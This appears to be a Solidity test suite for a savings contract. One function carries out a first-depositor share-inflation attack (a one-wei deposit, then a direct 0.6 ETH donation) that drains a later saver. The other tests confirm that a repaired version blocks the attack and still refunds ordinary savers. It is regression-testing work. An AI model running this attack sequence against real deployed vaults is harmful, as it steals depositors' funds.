// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.35;

import {Pot} from "contracts/pot/Pot.sol";
import {Pot as PotRepaired} from "contracts/pot/PotRepaired.sol";
import {expectReason} from "test/Reason.sol";

contract Saver {
    function put(Pot target) external payable returns (uint256 units) {
        return target.add{value: msg.value}();
    }

    function take(Pot target, uint256 units) external {
        target.take(units);
    }

    receive() external payable {}
}

contract PotTest {
    /// The attack. It reverts when the attacker does not get what the attack is after.
    function attack(Pot target) external {
        Saver attacker = new Saver();
        Saver saver = new Saver();

        // The attacker makes the smallest first deposit, then sends 0.6 ETH straight in.
        uint256 small = 1;
        uint256 units = attacker.put{value: small}(target);
        (bool ok, ) = address(target).call{value: 0.6 ether}("");
        require(ok, "the contract took no money");

        // The next saver puts in 1 ETH, and then both take their money out.
        uint256 theirs = saver.put{value: 1 ether}(target);
        attacker.take(target, units);
        saver.take(target, theirs);

        require(address(attacker).balance > small + 0.6 ether, "the attacker made no profit");
        require(address(saver).balance < 0.9 ether, "the next saver lost little or nothing");
    }

    function test_attack_works_on_pot() external {
        this.attack(new Pot());
    }

    /// The same steps against the repaired version. The reason is compared too, so a test that breaks by accident does not count.
    function test_same_attack_fails_on_repaired_pot() external {
        try this.attack(Pot(payable(address(new PotRepaired())))) {
            revert("the attack still works");
        } catch Error(string memory reason) {
            expectReason(reason, "the attacker made no profit");
        }
    }

    function test_repaired_pot_still_works() external {
        Pot pot = Pot(payable(address(new PotRepaired())));
        Saver first = new Saver();
        Saver second = new Saver();
        uint256 a = first.put{value: 1 ether}(pot);
        uint256 b = second.put{value: 2 ether}(pot);

        first.take(pot, a);
        second.take(pot, b);
        // Up to 1,001 wei may stay behind, from rounding and from what the repair locks.
        require(address(first).balance >= 1 ether - 1001, "the first saver lost money");
        require(address(second).balance >= 2 ether - 1001, "the second saver lost money");
    }
}
